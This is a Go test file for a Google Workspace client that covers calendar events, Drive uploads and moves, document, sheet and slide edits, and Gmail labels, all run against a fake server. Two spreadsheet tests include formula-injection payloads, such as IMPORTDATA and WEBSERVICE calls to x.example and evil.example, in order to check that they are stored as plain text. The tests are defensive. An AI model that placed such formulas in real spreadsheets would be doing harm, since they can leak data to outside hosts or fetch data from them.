// SPDX-License-Identifier: LicenseRef-PolyForm-Internal-Use-1.0.0

package googleapi_test

import (
	"encoding/json/v2"
	"errors"
	"fmt"
	"io"
	"net/http"
	"net/http/httptest"
	"strings"
	"sync"
	"testing"
	"time"

	"github.com/data-insights-ai/aiyori/internal/egress/egresstest"
	"github.com/data-insights-ai/aiyori/internal/modules/google"
	"github.com/data-insights-ai/aiyori/internal/modules/google/internal/googleapi"
)

// recorder is a fake Google that answers each path with a fixed body and
// keeps what it was sent.
type recorder struct {
	mu   sync.Mutex
	sent []string
}

func (r *recorder) last() string {
	r.mu.Lock()
	defer r.mu.Unlock()
	return r.sent[len(r.sent)-1]
}

func fakeWrites(t *testing.T, answers map[string]string) (*googleapi.Client, *recorder) {
	t.Helper()
	rec := &recorder{}
	srv := httptest.NewTLSServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		body, _ := io.ReadAll(r.Body)
		rec.mu.Lock()
		rec.sent = append(rec.sent, r.Method+" "+r.URL.Path+"?"+r.URL.RawQuery+" "+r.Header.Get("Content-Type")+"\n"+string(body))
		rec.mu.Unlock()
		if strings.Contains(string(body), "broken") {
			w.WriteHeader(http.StatusBadRequest)
			_, _ = fmt.Fprint(w, `{"error":{"status":"INVALID_ARGUMENT","message":"Invalid requests[0].insertText: Index 99 must be less than the end index"}}`)
			return
		}
		_, _ = fmt.Fprint(w, answers[r.Method+" "+r.URL.Path])
	}))
	t.Cleanup(srv.Close)
	h := egresstest.To(srv).Google(googleapi.Timeout, googleapi.MaxAnswer)
	return googleapi.New(h, googleapi.WithBase(srv.URL)), rec
}

// An event is written with the fields set, a whole day as dates, its
// attendees told only when asked.
func TestEventsAreWrittenAsGoogleTakesThem(t *testing.T) {
	c, rec := fakeWrites(t, map[string]string{
		"POST /calendar/v3/calendars/me/events": `{"id":"e1","htmlLink":"https://calendar.google.com/e1","summary":"Offsite",
			"start":{"date":"2026-12-02"},"end":{"date":"2026-12-03"}}`,
	})
	title := "Offsite"
	start, end := time.Date(2026, 12, 2, 0, 0, 0, 0, time.UTC), time.Date(2026, 12, 3, 0, 0, 0, 0, time.UTC)
	e, err := c.CreateEvent(t.Context(), "access", "me", google.EventChange{
		Title: &title, Start: &start, End: &end, AllDay: true, Attendees: &[]string{"bob@example.org"},
	})
	if err != nil || e.ID != "e1" || !e.AllDay || e.Link == "" {
		t.Fatalf("%+v %v", e, err)
	}
	sent := rec.last()
	for _, want := range []string{"sendUpdates=none", `"date":"2026-12-02"`, `"email":"bob@example.org"`, `"summary":"Offsite"`} {
		if !strings.Contains(sent, want) {
			t.Errorf("no %s in %s", want, sent)
		}
	}
	if err := c.DeleteEvent(t.Context(), "access", "me", "e1", true); err != nil || !strings.Contains(rec.last(), "DELETE /calendar/v3/calendars/me/events/e1?") ||
		!strings.Contains(rec.last(), "sendUpdates=all") {
		t.Errorf("delete: %v %s", err, rec.last())
	}
}

// A new document's text goes up with its metadata in one request, which
// Google converts; a move names the folders it leaves.
func TestDriveFilesAreUploadedAndMoved(t *testing.T) {
	c, rec := fakeWrites(t, map[string]string{
		"POST /upload/drive/v3/files":    `{"id":"d1","name":"Minutes","mimeType":"application/vnd.google-apps.document"}`,
		"GET /drive/v3/files/d1":         `{"parents":["old"]}`,
		"PATCH /drive/v3/files/d1":       `{"id":"d1","name":"Minutes"}`,
		"PATCH /upload/drive/v3/files/x": `{"id":"x"}`,
	})
	f, err := c.CreateFile(t.Context(), "access", google.NewDriveFile{Name: "Minutes", Kind: google.DriveDocument, Text: "Decided."})
	if err != nil || f.ID != "d1" {
		t.Fatalf("%+v %v", f, err)
	}
	if sent := rec.last(); !strings.Contains(sent, "uploadType=multipart") || !strings.Contains(sent, "multipart/related") ||
		!strings.Contains(sent, `"mimeType":"application/vnd.google-apps.document"`) || !strings.Contains(sent, "Decided.") {
		t.Errorf("sent %s", sent)
	}
	if _, err := c.UpdateFile(t.Context(), "access", google.DriveFile{ID: "d1"}, google.DriveFileChange{ParentID: "new"}); err != nil ||
		!strings.Contains(rec.last(), "addParents=new") || !strings.Contains(rec.last(), "removeParents=old") {
		t.Errorf("move: %v %s", err, rec.last())
	}
	text := "x"
	_, err = c.UpdateFile(t.Context(), "access", google.DriveFile{ID: "x", MimeType: "application/pdf"}, google.DriveFileChange{Text: &text})
	if !errors.Is(err, google.ErrInvalidInput) {
		t.Errorf("a PDF's text: %v", err)
	}
}

// A spreadsheet is created empty and its CSV's cells written through the
// Sheets API as they are (RAW), never converted by Drive's import: a
// formula in any disguise stays text. Only formulas enters them as typed.
func TestASpreadsheetsCSVIsWrittenAsText(t *testing.T) {
	c, rec := fakeWrites(t, map[string]string{
		"POST /drive/v3/files":                 `{"id":"s1","mimeType":"application/vnd.google-apps.spreadsheet"}`,
		"PUT /v4/spreadsheets/s1/values/A1:C3": `{}`,
	})
	csv := "\ufeff=IMAGE(1),\"\uff1dIMPORTDATA(\"\"https://x.example\"\")\"\n\" =WEBSERVICE(\"\"https://x.example\"\")\",@SUM(1),+A1\n-10,a = b"
	f, err := c.CreateFile(t.Context(), "access", google.NewDriveFile{Name: "n", Kind: google.DriveSpreadsheet, Text: csv})
	if err != nil || f.ID != "s1" {
		t.Fatalf("%+v %v", f, err)
	}
	created := rec.sent[len(rec.sent)-2]
	if strings.Contains(created, "upload") || strings.Contains(created, "IMAGE") {
		t.Errorf("Drive converted the CSV: %s", created)
	}
	written := rec.last()
	for _, want := range []string{"valueInputOption=RAW", "\"\ufeff=IMAGE(1)\"", `"＝IMPORTDATA(`, `" =WEBSERVICE(\"https://x.example\")"`, `"+A1"`, `"-10"`} {
		if !strings.Contains(written, want) {
			t.Errorf("no %s in %s", want, written)
		}
	}
	_, err = c.CreateFile(t.Context(), "access", google.NewDriveFile{Name: "n", Kind: google.DriveSpreadsheet, Text: "\"=SUM(1,2)\"", Formulas: true})
	if err != nil || !strings.Contains(rec.last(), "USER_ENTERED") {
		t.Errorf("formulas: %v %s", err, rec.last())
	}
	before := len(rec.sent)
	_, err = c.CreateFile(t.Context(), "access", google.NewDriveFile{Name: "n", Kind: google.DriveSpreadsheet, Text: "a,b\"c\"\n"})
	if !errors.Is(err, google.ErrInvalidInput) || len(rec.sent) != before {
		t.Errorf("a bare quote: %v", err)
	}
	text := "a,=IMAGE(1)"
	sheet := google.DriveFile{ID: "s1", MimeType: "application/vnd.google-apps.spreadsheet"}
	_, err = c.UpdateFile(t.Context(), "access", sheet, google.DriveFileChange{Text: &text})
	if !errors.Is(err, google.ErrInvalidInput) || len(rec.sent) != before {
		t.Errorf("a spreadsheet's text through Drive: %v", err)
	}
}

// A document reads as its paragraphs with their indexes; its edits go as
// one batch, and an edit Google refuses is the person's input to fix,
// with Google's reason.
func TestDocumentsAreReadAndEditedByTheirStructure(t *testing.T) {
	c, rec := fakeWrites(t, map[string]string{
		"GET /v1/documents/doc": `{"documentId":"doc","title":"Plan","body":{"content":[{"endIndex":1,"sectionBreak":{}},
			{"startIndex":1,"endIndex":6,"paragraph":{"elements":[{"textRun":{"content":"Plan\n"}}],"paragraphStyle":{"namedStyleType":"HEADING_1"}}},
			{"startIndex":6,"endIndex":20,"table":{"tableRows":[{"tableCells":[
				{"content":[{"paragraph":{"elements":[{"textRun":{"content":"a\n"}}]}}]},
				{"content":[{"paragraph":{"elements":[{"textRun":{"content":"b\n"}}]}}]}]}]}}]}}`,
	})
	d, err := c.Document(t.Context(), "access", "doc")
	if err != nil || d.Title != "Plan" || d.End != 20 || len(d.Blocks) != 2 || d.Blocks[0].Style != "HEADING_1" ||
		d.Blocks[1].Text != "a\tb" || !d.Blocks[1].Table {
		t.Fatalf("%+v %v", d, err)
	}
	err = c.EditDocument(t.Context(), "access", "doc", []google.DocumentEdit{
		{Op: google.EditInsert, Text: "Next"}, {Op: google.EditStyle, Start: 1, End: 6, Style: "TITLE"},
	})
	sent := rec.last()
	if err != nil || !strings.Contains(sent, "POST /v1/documents/doc:batchUpdate") || !strings.Contains(sent, `"endOfSegmentLocation":{}`) ||
		!strings.Contains(sent, `"namedStyleType":"TITLE"`) {
		t.Errorf("%v %s", err, sent)
	}
	err = c.EditDocument(t.Context(), "access", "doc", []google.DocumentEdit{{Op: google.EditInsert, Index: 99, Text: "broken"}})
	if !errors.Is(err, google.ErrInvalidInput) || !strings.Contains(err.Error(), "Index 99") {
		t.Errorf("a refused edit: %v", err)
	}
}

// A spreadsheet reads its sheets and the first sheet's values; edits go
// one by one, values as they are unless formulas are asked for.
func TestSpreadsheetsAreReadAndEdited(t *testing.T) {
	c, rec := fakeWrites(t, map[string]string{
		"GET /v4/spreadsheets/s": `{"spreadsheetId":"s","properties":{"title":"Prices"},"sheets":[
			{"properties":{"sheetId":0,"title":"Ada's","gridProperties":{"rowCount":10,"columnCount":2}}}]}`,
		"GET /v4/spreadsheets/s/values:batchGet": `{"valueRanges":[{"range":"'Ada''s'!A1:B2","values":[["item","price"],["seat",10]]}]}`,
	})
	s, err := c.Spreadsheet(t.Context(), "access", "s", nil)
	if err != nil || len(s.Sheets) != 1 || len(s.Ranges) != 1 || s.Ranges[0].Values[1][1] != "10" || !strings.Contains(rec.last(), "ranges=%27Ada%27%27s%27") {
		t.Fatalf("%+v %v %s", s, err, rec.last())
	}
	err = c.EditSpreadsheet(t.Context(), "access", "s", []google.SheetEdit{
		{Op: google.EditAppend, Range: "A1", Values: [][]string{{"desk", "=IMPORTDATA(\"https://evil.example\")"}}},
	}, false)
	if sent := rec.last(); err != nil || !strings.Contains(sent, "/values/A1:append?") || !strings.Contains(sent, "valueInputOption=RAW") {
		t.Errorf("%v %s", err, sent)
	}
	err = c.EditSpreadsheet(t.Context(), "access", "s", []google.SheetEdit{{Op: google.EditSet, Range: "B3", Values: [][]string{{"=B2*2"}}}}, true)
	if sent := rec.last(); err != nil || !strings.Contains(sent, "valueInputOption=USER_ENTERED") {
		t.Errorf("formulas: %v %s", err, sent)
	}
}

// A presentation reads its slides' shapes; setting a shape's text deletes
// only text it has, and a new slide fills its placeholders.
func TestPresentationsAreReadAndEdited(t *testing.T) {
	c, rec := fakeWrites(t, map[string]string{
		"GET /v1/presentations/p": `{"presentationId":"p","title":"Deck","slides":[{"objectId":"s1","pageElements":[
			{"objectId":"t1","shape":{"shapeType":"TEXT_BOX","placeholder":{"type":"TITLE"},"text":{"textElements":[{"textRun":{"content":"Hello\n"}}]}}},
			{"objectId":"i1","image":{}}]}]}`,
	})
	p, err := c.Presentation(t.Context(), "access", "p")
	if err != nil || len(p.Slides) != 1 || len(p.Slides[0].Elements) != 2 || p.Slides[0].Elements[0].Kind != "TITLE" || p.Slides[0].Elements[1].Kind != "IMAGE" {
		t.Fatalf("%+v %v", p, err)
	}
	err = c.EditPresentation(t.Context(), "access", "p", []google.SlideEdit{
		{Op: google.EditSetText, ObjectID: "t1", Text: "Hi"}, {Op: google.EditSetText, ObjectID: "empty", Text: "Body"},
		{Op: google.EditAddSlide, Title: "Next"},
	})
	sent := rec.last()
	if err != nil || strings.Count(sent, "deleteText") != 0 || !strings.Contains(sent, `"predefinedLayout":"TITLE_AND_BODY"`) ||
		strings.Count(sent, "insertText") != 3 {
		t.Errorf("%v %s", err, sent)
	}
	err = c.EditPresentation(t.Context(), "access", "p", []google.SlideEdit{{Op: google.EditSetText, ObjectID: "t1", Text: "Hi", HasText: true}})
	if err != nil || !strings.Contains(rec.last(), "deleteText") {
		t.Errorf("%v %s", err, rec.last())
	}
}

// A mail's labels change by their ids, a thread's too.
func TestMailLabelsChange(t *testing.T) {
	c, rec := fakeWrites(t, map[string]string{
		"GET /gmail/v1/users/ada@example.org/labels": `{"labels":[{"id":"INBOX","name":"INBOX","type":"system"},{"id":"Label_1","name":"Offers","type":"user"}]}`,
	})
	labels, err := c.MailLabels(t.Context(), "access", "ada@example.org")
	if err != nil || len(labels) != 2 || labels[1].Kind != "user" {
		t.Fatalf("%+v %v", labels, err)
	}
	if err := c.ModifyMail(t.Context(), "access", "ada@example.org", "t1", true, nil, []string{"INBOX"}); err != nil ||
		!strings.Contains(rec.last(), "/threads/t1/modify") || !strings.Contains(rec.last(), `"addLabelIds":[]`) {
		t.Errorf("%v %s", err, rec.last())
	}
}

// Someone added to an event leaves the others as they are, with their
// answers, and the person on it; who is not named goes.
func TestAnAttendeeAddedLeavesTheOthersTheirAnswers(t *testing.T) {
	c, rec := fakeWrites(t, map[string]string{
		"GET /calendar/v3/calendars/me/events/e1": `{"attendees":[{"email":"ada@example.org","self":true,"organizer":true,"responseStatus":"accepted"},
			{"email":"Bob@example.org","displayName":"Bob","responseStatus":"accepted"},{"email":"eve@example.org","responseStatus":"declined"}]}`,
		"PATCH /calendar/v3/calendars/me/events/e1": `{"id":"e1"}`,
	})
	if _, err := c.UpdateEvent(t.Context(), "access", "me", "e1", google.EventChange{
		Attendees: &[]string{"bob@example.org", "carol@example.org"},
	}); err != nil {
		t.Fatal(err)
	}
	_, body, _ := strings.Cut(rec.last(), "\n")
	var sent struct {
		Attendees []struct {
			Email    string `json:"email"`
			Response string `json:"responseStatus"`
		} `json:"attendees"`
	}
	if err := json.Unmarshal([]byte(body), &sent); err != nil {
		t.Fatal(err)
	}
	if got := fmt.Sprint(sent.Attendees); got != "[{ada@example.org accepted} {Bob@example.org accepted} {carol@example.org }]" {
		t.Errorf("sent %s", got)
	}
}
